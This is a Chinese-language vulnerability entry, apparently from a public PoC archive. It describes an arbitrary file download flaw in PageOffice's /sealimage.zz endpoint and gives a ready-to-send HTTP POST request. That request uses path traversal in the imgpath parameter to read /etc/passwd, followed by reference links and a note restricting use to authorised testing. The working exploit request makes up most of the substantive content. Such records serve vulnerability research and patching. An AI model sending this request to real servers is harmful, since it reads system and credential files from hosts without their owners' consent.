---
title: PageOffice /sealimage.zz 文件读取漏洞
cve: ''
severity: 高危
type: 文件读取
vendor: ''
product: PageOffice
published: '2025-09-19'
poc: Public
language: http
source: https://gobysec.net/updates#PageOffice
biupoc_url: https://poc.biu.life/ti/_Zwyixil5RPTSdbcmocnOENqsmXhFyac7yDkpzt0MTpnXZSkquxF7gMvJfEbOfKpzcnD6fqAejHq5DCMPuSIdFr_mg
references:
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-46862
- https://zone.ci/aliyun/ali_nonvd/244788.html
- https://avd.aliyun.com/detail?id=AVD-2025-1780971
- https://github.com/zhuozhengsoft/springmvc-pageoffice
- https://blog.csdn.net/weixin_28895791/article/details/119659249
- https://www.cnblogs.com/liuys635/p/12692749.html
- https://stack.chaitin.com/techblog/detail/180
---

# PageOffice /sealimage.zz 文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_Zwyixil5RPTSdbcmocnOENqsmXhFyac7yDkpzt0MTpnXZSkquxF7gMvJfEbOfKpzcnD6fqAejHq5DCMPuSIdFr_mg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取
- **影响产品**：PageOffice
- **收录日期**：2025-09-19
- **PoC 状态**：Public

## 描述

PageOffice 存在任意文件下载漏洞

## PoC

```http
POST /sealimage.zz?imgtype=*/*&imgpath=../../../../../../../../../etc/passwd HTTP/1.1
Host: 
Accept: */*
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Connection: keep-alive
Content-Length: 0
```

独立文件：[`pocs/2025/2025_pageoffice-sealimage-zz-文件读取漏洞.http`](../../pocs/2025/2025_pageoffice-sealimage-zz-文件读取漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#PageOffice
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-46862
- https://zone.ci/aliyun/ali_nonvd/244788.html
- https://avd.aliyun.com/detail?id=AVD-2025-1780971
- https://github.com/zhuozhengsoft/springmvc-pageoffice
- https://blog.csdn.net/weixin_28895791/article/details/119659249
- https://www.cnblogs.com/liuys635/p/12692749.html
- https://stack.chaitin.com/techblog/detail/180
